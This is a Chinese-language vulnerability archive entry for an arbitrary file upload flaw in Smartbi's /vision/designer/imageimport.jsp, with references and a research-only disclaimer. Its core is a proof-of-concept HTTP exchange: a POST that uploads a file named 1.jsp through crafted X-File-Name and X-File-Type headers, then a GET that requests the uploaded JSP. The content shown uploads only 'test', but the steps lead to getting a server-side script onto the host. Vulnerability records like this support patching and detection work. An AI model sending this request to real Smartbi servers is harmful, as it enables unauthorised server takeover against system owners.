---
title: Smartbi /imageimport.jsp 存在任意文件上传
cve: ''
severity: 高危
type: 任意文件上传
vendor: smartbi
product: Smartbi
published: '2025-09-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10126.html
biupoc_url: https://poc.biu.life/ti/6-uqFVcNjrS8kl5AHTsOH0yh8eL6xFxFJTKTWmjBWuXala3QOYLEnxlDv91rcvqF6F4D0PkE9y9AJnEVBzbCUpgoUX6nbWhQ34SZTQ
references:
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/SmartBi/SmartBi%E5%85%A8%E7%89%88%E6%9C%AC%20SQl%E6%B3%A8%E5%85%A5%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/SmartBi%E5%85%A8%E7%89%88%E6%9C%AC%20SQl%E6%B3%A8%E5%85%A5%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.smartbi.com.cn/patchinfo
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# Smartbi /imageimport.jsp 存在任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6-uqFVcNjrS8kl5AHTsOH0yh8eL6xFxFJTKTWmjBWuXala3QOYLEnxlDv91rcvqF6F4D0PkE9y9AJnEVBzbCUpgoUX6nbWhQ34SZTQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件上传
- **影响产品**：Smartbi
- **收录日期**：2025-09-03
- **PoC 状态**：Public

## 描述

Smartbi存在文件上传漏洞，攻击者可利用该漏洞通过上传恶意文件来获取服务器权限。

## PoC

```http
POST /vision/designer/imageimport.jsp HTTP/1.1
Host: 
Cookie: UserLogging=false; FQConfigLogined=; FQPassword=; JSESSIONID=AAEDEBC8984E4F540DFAAF8C0F932035
X-File-Type: image
X-File-Name: 1.jsp
Connection: close
Upgrade-Insecure-Requests: 1
Content-Type: multipart/form-data; boundary=---------------------------2927288396864

test


GET /vision/designer/images/1.jsp
```

独立文件：[`pocs/2025/2025_smartbi-imageimport-jsp-存在任意文件上传.http`](../../pocs/2025/2025_smartbi-imageimport-jsp-存在任意文件上传.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10126.html
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/SmartBi/SmartBi%E5%85%A8%E7%89%88%E6%9C%AC%20SQl%E6%B3%A8%E5%85%A5%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/SmartBi%E5%85%A8%E7%89%88%E6%9C%AC%20SQl%E6%B3%A8%E5%85%A5%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.smartbi.com.cn/patchinfo
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
